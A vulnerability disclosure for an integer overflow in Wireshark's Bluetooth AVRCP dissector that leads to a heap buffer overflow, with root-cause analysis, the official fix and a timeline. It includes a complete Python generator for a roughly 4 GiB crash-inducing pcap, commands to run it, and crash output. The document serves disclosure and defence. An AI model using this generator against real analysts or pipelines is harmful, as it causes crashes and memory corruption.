# Wireshark Bluetooth AVRCP Dissector: Integer Overflow in Vendor-Dependent PDU Fragment Reassembly Leading to ~4 GiB Heap Buffer Overflow

> **wnpa-sec-2026-91** · Bluetooth AVRCP Profile · Fixed in Wireshark 4.4.18 / 4.6.8

| | |
|---|---|
| **Advisory** | [wnpa-sec-2026-91](https://www.wireshark.org/security/wnpa-sec-2026-91) |
| **Affected versions** | 4.4.0 → 4.4.17, 4.6.0 → 4.6.7 (and all development snapshots in between) |
| **Fixed versions** | 4.4.18, 4.6.8 |
| **Affected component** | `epan/dissectors/packet-btavrcp.c` — `dissect_vendor_dependent()` |
| **Bug class** | CWE-190 (Integer Overflow / Wraparound) → CWE-122 (Heap-based Buffer Overflow) |
| **Severity** | High (memory corruption, attacker-controlled ~4 GiB overwrite; practical impact is DoS) |
| **Issue** | [Wireshark issue #21488](https://gitlab.com/wireshark/wireshark/-/issues/21488) |
| **Fix commits** | `1b59980832` (master), `b302764efd2` (release-4.6), `539e5ba4c6` (release-4.4) |
| **Discovered / reported** | 2026-08-07 / 2026-08-09 |
| **Fix authored** | 2026-08-09 (John Thacker) · **Advisory published** 2026-08-12 |

---

## 1. Summary

The Bluetooth AVRCP dissector in Wireshark contains an **unchecked `uint32_t` accumulator** in its hand-rolled vendor-dependent PDU fragment reassembly. When a reassembled PDU exceeds 4 GiB — reachable with a ~4 GiB pcap containing 131,125 frames — the length sum **wraps to ~130 KB**, `wmem_alloc()` allocates only that tiny buffer, and the subsequent `memcpy` loop writes the **entire ~4 GiB of attacker-controlled payload** past the allocation boundary. On a stock, unmodified Wireshark this produces an immediate crash (SIGBUS / exit 138 on macOS ARM64); the official fix confirms it as a heap overflow, not merely a DoS.

Two properties make this finding particularly interesting:

1. **Zero configuration, fully automatic routing.** The PoC pcap uses the standard Bluetooth protocol stack — `HCI H4 → HCI ACL → L2CAP (PSM 0x0017) → AVCTP (PID 0x110E) → AVRCP` — and every layer routes to the next through Wireshark's built-in tables. No `-d` Decode-As flags, no preferences, no source patches. Just open the pcap.

2. **The entire 4 GiB payload is accumulated in `wmem_file_scope()`** before the overflow fires, so the corrupting data is already resident in Wireshark's memory and is written verbatim past the undersized destination.

---

## 2. Background: AVRCP Vendor-Dependent PDU Fragmentation

AVRCP (Audio/Video Remote Control Profile) is the Bluetooth profile used by media remotes. It rides on AVCTP (Audio/Video Control Transport Protocol), which in turn rides on L2CAP, carried over HCI ACL, commonly captured as HCI H4 (DLT 187).

The stack layers in the PoC:

```
HCI H4 (type 0x02)
└─ HCI ACL         (chandle=0x0001, pb_flag=0x03)
   └─ L2CAP        (CID 0x0002 — connectionless channel; no signaling/connection setup needed)
      └─ PSM 0x0017 (AVCTP-Control, little-endian)
         └─ AVCTP  (SINGLE packet, cr=0 → command, PID 0x110E → AVRCP)
            └─ AVRCP (ctype=Control, opcode=Vendor-Dependent 0x00)
               └─ vendor-dependent sub-header (7 bytes):
                  company_id:3 | pdu_id:1 | rfa(6)|packet_type(2):1 | param_len:2
```

AVRCP vendor-dependent PDUs larger than a single packet are fragmented across multiple AVCTP packets. The dissector implements the reassembly state machine by hand in `dissect_vendor_dependent()`:

| Packet type | Wire value | Dissector behavior |
|---|---|---|
| `START` | 1 | Creates a `fragment_t`, stores the first fragment. `state = 0` |
| `CONTINUE` | 2 | Stores the fragment **only if `state == 1`**, then `state = 0` |
| `END` | 3 | Stores the final fragment **only if `state == 1`**, then `state = 2` and triggers reassembly |
| `REQUEST_CONTINUING_RESPONSE` (pdu_id 0x40, `cr=0` → command) | 0 | `state = 1` (signals "ready for more") |

So a valid fragmented exchange is an alternating sequence:

```
START → REQ_CONT → CONTINUE → REQ_CONT → CONTINUE → ... → REQ_CONT → END → reassemble
  (state 0)  (0→1)    (1→0)      (0→1)      (1→0)             (0→1)   (1→2)
```

Every stored fragment (`data_fragment_t`) is a `{ uint32_t length; uint8_t *data; }` pair, and **all fragment data is allocated in `wmem_file_scope()`** — meaning the attacker's payload stays resident in memory until the capture file is closed, and is later copied verbatim during reassembly.

---

## 3. Root Cause

### 3.1 The vulnerable code

`dissect_vendor_dependent()`, `epan/dissectors/packet-btavrcp.c` (vulnerable version, ~commit `077d999dff57`; all line numbers below refer to that revision):

```c
length = 0;                                          /* line 1190 */
if (fragment->state == 2) {
    unsigned    i_length = 0;
    uint8_t    *reassembled;

    /* Pass 1: sum the stored fragment sizes ... */
    for (i_frame = 1; i_frame <= fragment->count; ++i_frame) {
        data_fragment = (data_fragment_t *)wmem_tree_lookup32_le(
            fragment->fragments, i_frame);
        if (data_fragment)
            length += data_fragment->length;         /* line 1198 — INTEGER OVERFLOW */
    }

    /* ... into a uint32_t 'length', then allocate exactly that. */
    reassembled = (uint8_t *) wmem_alloc(pinfo->pool, length);   /* line 1201 — TINY ALLOC */

    /* Pass 2: copy every fragment into the undersized buffer. */
    for (i_frame = 1; i_frame <= fragment->count; ++i_frame) {
        data_fragment = (data_fragment_t *)wmem_tree_lookup32_le(
            fragment->fragments, i_frame);
        if (data_fragment) {
            memcpy(reassembled + i_length,           /* line 1206 — HEAP BUFFER OVERFLOW */
                    data_fragment->data,
                    data_fragment->length);
            i_length += data_fragment->length;       /* line 1209 — also uint32_t, also wraps */
        }
    }
```

The `length` accumulator (declared `unsigned length;` at line 1008) is 32-bit on all supported platforms. Each `data_fragment->length` was recorded at storage time from `tvb_reported_length_remaining()`, i.e. up to the maximum ACL frame payload the wire can carry (~65,511 bytes per fragment with this packet stack). The dissector places **no limit on `fragment->count`**, so a sufficiently long chain of fragments drives the 32-bit sum past 2³².

### 3.2 The wrap

```
65,563 fragments × 65,511 bytes = 4,295,097,693 = 0x1_0001_FD5D
                              └─ wraps to 0x0001FD5D = 130,397
```

So after the first pass, `length == 130,397` while the tree still holds **65,563 fragments totaling ~4.29 GiB**. The allocation is 130 KB. The second pass then executes 65,563 `memcpy` calls with a combined source size of ~4.29 GiB into that 130 KB buffer. Both the destination offset `i_length` and the copy sizes are attacker-controlled to the extent that the wire format allows (any payload, not just `\x41`).

The overflow is entirely deterministic: `wmem_alloc()` of an absurdly large size never fails, because it never sees the large size — the wrap happens *before* the allocation. The allocation succeeds, and the corruption is guaranteed.

---

## 4. Trigger Condition & Frame Math

### 4.1 Per-frame overhead

```
H4 type byte          1
HCI ACL header        4
L2CAP header (len+cid)4
PSM                   2
AVCTP header          3   (transaction|type|cr|ipid : 1, PID : 2)
AVRCP outer           3   (ctype|subunit : 1, subunit_id : 1, opcode : 1)
vendor-dependent sub  7   (company_id:3, pdu_id:1, rfa|pkt_type:1, param_len:2)
────────────────────────
total overhead        24 bytes per data frame
```

The HCI ACL Data Total Length field is 16-bit (max 65,535), so the maximum fragment payload is **65,535 − 24 = 65,511 bytes**.

### 4.2 Minimum fragment count

`⌊2³² / 65,511⌋ = 65,561`, so **65,562 fragments** is the first count whose sum exceeds 2³². The PoC generator uses **65,563** (+2 margin) for reliability.

Because every data fragment needs a preceding `REQUEST_CONTINUING_RESPONSE` frame, the pcap contains:

```
65,563 data frames + 65,562 REQ_CONT frames = 131,125 frames
```

Total capture size: **4.01 GiB** (4,300,408,279 bytes).

### 4.3 Why no L2CAP connection setup is needed

The capture uses the L2CAP **connectionless channel** (CID `0x0002`), which requires no L2CAP signaling exchange (no connection request, no configuration). The PSM field directly names AVCTP, and Wireshark's `bluetooth.uuid` table maps AVCTP PID `0x110E` straight to the AVRCP dissector. The pcap is fully self-contained.

---

## 5. Proof of Concept

### 5.1 Generator (`pocs/gen_btavrcp_u32.py`)

```python
#!/usr/bin/env python3
"""
btavrcp uint32_t fragment reassembly overflow — 4GB pcap generator
===================================================================

Target : packet-btavrcp.c — dissect_vendor_dependent()
  Line 1198: length += data_fragment->length   (uint32_t wrap)
  Line 1201: wmem_alloc(pinfo->pool, length)    (tiny alloc)
  Line 1206: memcpy(reassembled + i_length, ...) (heap overflow)

Packet stack: DLT_BLUETOOTH_H4 → HCI ACL → L2CAP connless (PSM 0x0017)
              → AVCTP SINGLE (PID 0x110E) → AVRCP vendor_dependent

AVRCP fragment state machine:
  START (state=0) → REQ_CONT (0→1) → CONTINUE (1→0) → REQ_CONT (0→1) → ...
  ... → REQ_CONT (0→1) → END (1→2, reassemble)

65,563 data fragments × 65,511 bytes = > 4 GiB → uint32_t wraps to ~130 KB
"""

import struct
import sys
import os

# ── constants ──────────────────────────────────────────────────────────────
DLT_BLUETOOTH_H4  = 187
CHANDLE           = 0x0001
CID_CONNLESS      = 0x0002
PSM_AVCTP         = 0x0017
PID_AVRCP         = 0x110E
OUI_BT            = 0x001958
TRANSACTION       = 0

# AVRCP
AVRCP_VENDOR_DEP  = 0x00
AVRCP_REQ_CONT    = 0x40
PKT_TYPE_START    = 0x01
PKT_TYPE_CONTINUE = 0x02
PKT_TYPE_END      = 0x03
CTYPE_CONTROL     = 0x00

# ── wire sizes ──────────────────────────────────────────────────────────────
# Per-frame wire overhead:
#   H4(1) + ACL(4) + L2CAP length(2)+cid(2) + PSM(2)
#   + AVCTP(3) + AVRCP outer(3) + vendor_sub(7)
#   = 24 bytes total overhead
# ACL Data Total Length (16-bit, max 65535) = L2CAP frame size
#   = L2CAP_hdr(4) + PSM(2) + AVCTP(3) + AVRCP(3) + sub(7) + payload
#   = 19 + payload
# payload ≤ 65535 - 19 = 65516
# We use a slightly conservative 65511 (= 65535 - 24) for simplicity;
# the 5-byte difference is immaterial for the overflow.
OVERHEAD_DATA     = 24        # H4+ACL+L2CAP+PSM+AVCTP+AVRCP+vendor_sub
MAX_FRAME         = 65535     # ACL total length field max
MAX_PAYLOAD       = MAX_FRAME - OVERHEAD_DATA  # 65511

# Number of data fragments to overflow uint32_t
N_FRAGS = (0x100000000 // MAX_PAYLOAD) + 2

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                   "btavrcp_u32_overflow.pcap")


# ── pre-built packet templates ──────────────────────────────────────────────

def _acl_wrap(l2cap_payload):
    """Build H4+ACL wrapper around an L2CAP payload."""
    l2cap_frame = struct.pack("<HH", len(l2cap_payload), CID_CONNLESS) + l2cap_payload
    acl_flags = (0x03 << 12) | CHANDLE   # PB=0b11 (first non-auto-flushable)
    acl_hdr = struct.pack("<HH", acl_flags, len(l2cap_frame))
    return bytes([0x02]) + acl_hdr + l2cap_frame


def _l2cap_psm(psm, payload):
    """L2CAP connectionless: PSM (2 LE) + data."""
    return struct.pack("<H", psm) + payload


def _avctp_single(pid, cr=0):
    """AVCTP SINGLE: transaction|type=0|cr|ipid=0 (1B) + PID (2B BE)."""
    b0 = (TRANSACTION << 4) | (0 << 2) | (cr << 1) | 0
    return struct.pack("!BH", b0, pid)


def _avrcp_vendor_sub(pdu_id, packet_type, payload_len):
    """AVRCP vendor-dependent sub-header (7 bytes):
       company_id:3 | pdu_id:1 | rfa(6)|packet_type(2):1 | param_len:2"""
    return bytes([(OUI_BT >> 16) & 0xFF,
                  (OUI_BT >> 8) & 0xFF,
                   OUI_BT & 0xFF]) + \
           bytes([pdu_id]) + \
           bytes([packet_type & 0x03]) + \
           struct.pack("!H", payload_len)


def _build_avrcp_data_frame(pdu_id, packet_type, ctype, payload):
    """Build complete AVRCP data frame (START/CONTINUE/END)."""
    # AVRCP outer header (3B): ctype|rfa|subunit_type|subunit_id|opcode
    avrcp_outer = bytes([ctype << 4, 0x00, AVRCP_VENDOR_DEP])
    # vendor-dependent sub-header (7B)
    sub = _avrcp_vendor_sub(pdu_id, packet_type, len(payload))
    # AVCTP
    avctp = _avctp_single(PID_AVRCP, cr=0)
    # L2CAP → H4 ACL
    l2cap = _l2cap_psm(PSM_AVCTP, avctp + avrcp_outer + sub + payload)
    return _acl_wrap(l2cap)


def _build_req_cont_frame(continuing_pdu_id):
    """Build REQUEST_CONTINUING_RESPONSE (pdu_id=0x40), is_command=true (cr=0).
    Payload: continuing_pdu_id (1B)."""
    # AVRCP outer: ctype=CONTROL, opcode=VENDOR_DEPENDENT
    avrcp_outer = bytes([CTYPE_CONTROL << 4, 0x00, AVRCP_VENDOR_DEP])
    # vendor sub: pdu_id=0x40, packet_type=SINGLE(0), param_len=1
    sub = _avrcp_vendor_sub(AVRCP_REQ_CONT, 0x00, 1)
    payload = bytes([continuing_pdu_id])
    avctp = _avctp_single(PID_AVRCP, cr=0)  # cr=0 → is_command=true
    l2cap = _l2cap_psm(PSM_AVCTP, avctp + avrcp_outer + sub + payload)
    return _acl_wrap(l2cap)


# ── pcap helpers ────────────────────────────────────────────────────────────
def pcap_hdr():
    return struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, DLT_BLUETOOTH_H4)

def pcap_rec(ts_sec, pkt):
    return struct.pack("<IIII", ts_sec, 0, len(pkt), len(pkt)) + pkt


# ── main ────────────────────────────────────────────────────────────────────
def main():
    total_payload = N_FRAGS * MAX_PAYLOAD
    actual_total = total_payload          # sum of data_fragment->length values
    actual_wrap = actual_total & 0xFFFFFFFF

    print(f"[*] btavrcp uint32_t overflow generator", file=sys.stderr)
    print(f"    {N_FRAGS} data fragments × {MAX_PAYLOAD} bytes = {actual_total/(1024**3):.2f} GiB", file=sys.stderr)
    print(f"    Wrap: 0x{actual_total:010x} → alloc = 0x{actual_wrap:04x} ({actual_wrap} bytes)", file=sys.stderr)
    print(f"    Total frames: {2*N_FRAGS - 1} ({N_FRAGS} data + {N_FRAGS-1} REQ_CONT)", file=sys.stderr)
    print(f"    Output: {OUT}", file=sys.stderr)

    payload = b"\x41" * MAX_PAYLOAD
    seq = 0

    with open(OUT, "wb") as f:
        f.write(pcap_hdr())

        # Frame 1: START (state=0)
        f.write(pcap_rec(seq, _build_avrcp_data_frame(
            AVRCP_VENDOR_DEP, PKT_TYPE_START, CTYPE_CONTROL, payload)))
        seq += 1

        # Alternating: REQ_CONT → CONTINUE
        for i in range(1, N_FRAGS - 1):
            # REQUEST_CONTINUING_RESPONSE (state → 1)
            f.write(pcap_rec(seq, _build_req_cont_frame(0x00)))
            seq += 1
            # CONTINUE (state 1 → 0, stores fragment)
            f.write(pcap_rec(seq, _build_avrcp_data_frame(
                AVRCP_VENDOR_DEP, PKT_TYPE_CONTINUE, CTYPE_CONTROL, payload)))
            seq += 1

            if i % 10000 == 0:
                acc = (i + 1) * MAX_PAYLOAD
                print(f"    [{i+1}/{N_FRAGS-1}] acc=0x{acc:010x} ({acc/(1024**3):.1f} GiB)", file=sys.stderr)

        # Final REQ_CONT + END
        f.write(pcap_rec(seq, _build_req_cont_frame(0x00)))
        seq += 1
        f.write(pcap_rec(seq, _build_avrcp_data_frame(
            AVRCP_VENDOR_DEP, PKT_TYPE_END, CTYPE_CONTROL, payload)))
        seq += 1

    size = os.path.getsize(OUT)
    print(f"[*] Done: {size/(1024**3):.2f} GiB, {seq} frames", file=sys.stderr)
    print(f"[*] Open in Wireshark (no -d needed): {OUT}", file=sys.stderr)
    print(f"[*] Allocation size after wrap: {actual_wrap} bytes (0x{actual_wrap:04x})", file=sys.stderr)


if __name__ == "__main__":
    main()
```

It generates the DLT_BLUETOOTH_H4 (linktype 187) capture described above with the frame sequence:

```
Frame 1:      START (pdu_id=0x00, packet_type=0x01)   + 65,511-byte payload
Frame 2:      REQUEST_CONTINUING_RESPONSE (pdu_id=0x40, param_len=1, continuing_pdu_id=0x00)
Frame 3:      CONTINUE (packet_type=0x02)             + 65,511-byte payload
Frame 4:      REQUEST_CONTINUING_RESPONSE
Frame 5:      CONTINUE + payload
...
Frame 131,123: CONTINUE (fragment #65,562) + payload
Frame 131,124: REQUEST_CONTINUING_RESPONSE
Frame 131,125: END (packet_type=0x03) + 65,511-byte payload   → triggers reassembly
```

Note the OUI encoding trap: the Bluetooth `company_id` is **3 bytes on the wire** — `bytes([(OUI>>16)&0xFF, (OUI>>8)&0xFF, OUI&0xFF])` — not the 4 bytes `struct.pack("!I", OUI << 8)` would produce, which misparses every subsequent field. The `AVCTP cr` bit is set to 0 so `is_command == true`; the `REQUEST_CONTINUING_RESPONSE` handler only advances the state machine for commands.

### 5.2 Running it

```bash
# Generate (~10 minutes, ~12 GB free disk space for temp + output)
python3 gen_btavrcp_u32.py

# Stock Wireshark — crash expected
tshark -r btavrcp_u32_overflow.pcap > /dev/null; echo "EXIT=$?"
# EXIT=138
```

`tshark` and the Wireshark GUI both crash **with no `-d` flags, no preferences, no source patches**.

### 5.3 Crash evidence

**Stock Wireshark 4.6.7 (Homebrew, macOS/ARM64):**

```
EXIT=138          # 128 + 10 = SIGBUS
```

SIGBUS is the expected signal on Apple Silicon for writes into unmapped memory — consistent with a `memcpy` walking ~4 GiB past a 130 KB allocation and running off the end of the mapped heap.

**AddressSanitizer confirmation (Docker, `Dockerfile.btavrcp`):** for rapid iteration the reproducer narrows the accumulator to `uint16_t` (the same defect, scaled down so a 40 KB×2 pcap suffices), with the wmem scopes forced to `WMEM_ALLOCATOR_SIMPLE` so ASan can see past the sub-allocator. The resulting report:

```
==8==ERROR: AddressSanitizer: unknown-crash on address 0x528000000100
WRITE of size 40000 at 0x528000000100 thread T0
    #0 memcpy
    #1 dissect_vendor_dependent /build/.../packet-btavrcp.c:1206
    #2 dissect_btavrcp  /build/.../packet-btavrcp.c:2083
    ...
    #8  dissect_btavctp  /build/.../packet-btavctp.c:217
    #10 dissect_btl2cap  /build/.../packet-btl2cap.c:3090
    #14 dissect_bthci_acl /build/.../packet-bthci_acl.c:422
    #18 dissect_hci_h4   /build/.../packet-hci_h4.c:97
    #22 dissect_bluetooth /build/.../packet-bluetooth.c:875

0x528000003980 is located 0 bytes after 14464-byte region [0x528000000100,0x528000003980)
allocated by:
    #3 dissect_vendor_dependent /build/.../packet-btavrcp.c:1201
```

The allocation size `14,464 = 80,000 mod 65,536` — the `uint16_t` wrap — and the write begins exactly at the end of the allocation. This is the same defect at the same lines; the full `uint32_t` path is verified end-to-end by the stock crash in §5.2 (the 4 GiB pcap is impractical to run under ASan).

The pcap itself is well-formed: `tshark` dissects frame 1 as

```
Frame 1: 65535 bytes on wire
    [Protocols in frame: bluetooth:hci_h4:bthci_acl:btl2cap:btavctp:btavrcp]
Bluetooth HCI H4           HCI Packet Type: ACL Data (0x02)
Bluetooth HCI ACL Packet   Connection Handle: 0x001, Data Total Length: 65530
Bluetooth L2CAP Protocol   CID: Connectionless Channel (0x0002), PSM: AVCTP-Control (0x0017)
Bluetooth AVCTP Protocol   Packet Type: Single (0x0), Profile Identifier: A/V Remote Control (0x110e)
Bluetooth AVRCP Profile    Ctype: Control (0x0), Opcode: Vendor dependent (0x00)
                           Company ID: 00:19:58 (Bluetooth SIG, Inc.)
                           Packet Type: Start (0x1), Parameter Length: 65511
```

and the final frame as `Packet Type: End (0x3)` — the state machine is followed legitimately at every step; no malformed-packet fallbacks are involved.

---

## 6. Exploitability Assessment

An attacker hands a 4 GiB pcap to a Wireshark user or to an automated analysis pipeline (sandbox, IDS forensics, pcap ingestion); `tshark`/`wireshark` dies while dissecting it. The corruption is a genuine ~4 GiB attacker-controlled overwrite past a 130 KB heap allocation, so the underlying class is CWE-190 → CWE-122 rather than a pure DoS — but turning it into reliable code execution would require additional exploitation work beyond this report, and has not been demonstrated.

---

## 7. The Official Fix

The fix ([`1b59980832`](https://gitlab.com/wireshark/wireshark/-/commit/1b59980832), "BT AVRCP: Do not overflow on too large reassemblies") replaces both unchecked accumulations with overflow-checked arithmetic and truncates at `INT32_MAX`:

```c
unsigned    i_length = 0, new_i_length;
bool        too_long = false;

for (i_frame = 1; i_frame <= fragment->count; ++i_frame) {
    data_fragment = (data_fragment_t *)wmem_tree_lookup32_le(fragment->fragments, i_frame);
    if (data_fragment) {
        if (ckd_add(&length, length, data_fragment->length) || length > INT32_MAX) {
            /* Unsigned lengths are not yet fully supported (#20103, but
             * also possibly a Qt limitation.) */
            length = INT32_MAX;
            break;
        }
    }
}

reassembled = (uint8_t *) wmem_alloc(pinfo->pool, length);
...
for (i_frame = 1; i_frame <= fragment->count; ++i_frame) {
    data_fragment = (data_fragment_t *)wmem_tree_lookup32_le(fragment->fragments, i_frame);
    if (data_fragment) {
        if (ckd_add(&new_i_length, i_length, data_fragment->length) || new_i_length > length) {
            memcpy(reassembled + i_length, data_fragment->data, length - i_length);
            too_long = true;
            break;
        }
        memcpy(reassembled + i_length, data_fragment->data, data_fragment->length);
        i_length = new_i_length;
    }
}
```

plus a new generated diagnostic field `btavrcp.reassembled.too_long_fragment` ("Reassembled PDU too long").

Two observations on the fix:

1. It addresses both wrap sites — the **sum** and the **destination offset** `i_length` — which is correct; fixing only `length` would have left a second overflow.
2. It deliberately **truncates rather than errors out** (`length = INT32_MAX`, partial copy, generated warning field). The commit message acknowledges this is a stopgap: unsigned tvbuffer lengths are not yet supported everywhere (#20103). A cleaner fix — the one originally recommended in the bug report — is a 64-bit accumulator plus an explicit rejection of reassemblies above a sane bound. Truncation also means oversized-but-valid reassemblies now yield a partial PDU display, an intentional trade-off.

The commit also notes the same pattern was previously fixed elsewhere ("Similar to #21423 / 9f68da57d3") and carries an `XXX` comment that this dissector should be migrated to the standard reassembly API — which would have prevented this class of bug entirely.

---

## 8. Timeline

| Date | Event |
|---|---|
| 2026-08-07 | Vulnerability discovered; root cause confirmed against Wireshark `077d999dff57` |
| 2026-08-09 | Reported with PoC generator and fix recommendation; 4.01 GiB reproducer pcap generated |
| 2026-08-09 | John Thacker commits the fix to master, release-4.6, release-4.4 (`1b59980832` / `b302764efd2` / `539e5ba4c6`); fixes [issue #21488](https://gitlab.com/wireshark/wireshark/-/issues/21488) |
| 2026-08-12 | Advisory [wnpa-sec-2026-91](https://www.wireshark.org/security/wnpa-sec-2026-91) published; Wireshark 4.4.18 / 4.6.8 ship the fix |

---

## 9. Mitigations

- **Update** to Wireshark ≥ 4.4.18 or ≥ 4.6.8.
- Until then: avoid opening untrusted captures, or use a build with the fix backported.
- Wireshark's built-in reassembly-depth/truncation settings do **not** mitigate this bug — the dissector's manual reassembly bypasses the standard reassembly API that enforces those limits (the same observation that motivated the fix's `XXX` comment).

---

## 10. References

- [wnpa-sec-2026-91 — Bluetooth AVRCP Profile](https://www.wireshark.org/security/wnpa-sec-2026-91)
- [Fix commit `1b59980832` — "BT AVRCP: Do not overflow on too large reassemblies"](https://gitlab.com/wireshark/wireshark/-/commit/1b59980832)
- [Wireshark issue #21488](https://gitlab.com/wireshark/wireshark/-/issues/21488)
- [Wireshark 4.6.8 release notes](https://www.wireshark.org/update/relnotes/wireshark-4.6.8.html)
- [Wireshark 4.4.18 release notes](https://www.wireshark.org/update/relnotes/wireshark-4.4.18.html)
- Local artifacts in this directory: `btavrcp_u32_rce_report.md` (full analysis), `gen_btavrcp_u32.py` (generator), `btavrcp_u32_overflow.pcap` (4.01 GiB PoC), `Dockerfile.btavrcp` (ASan reproduction harness)
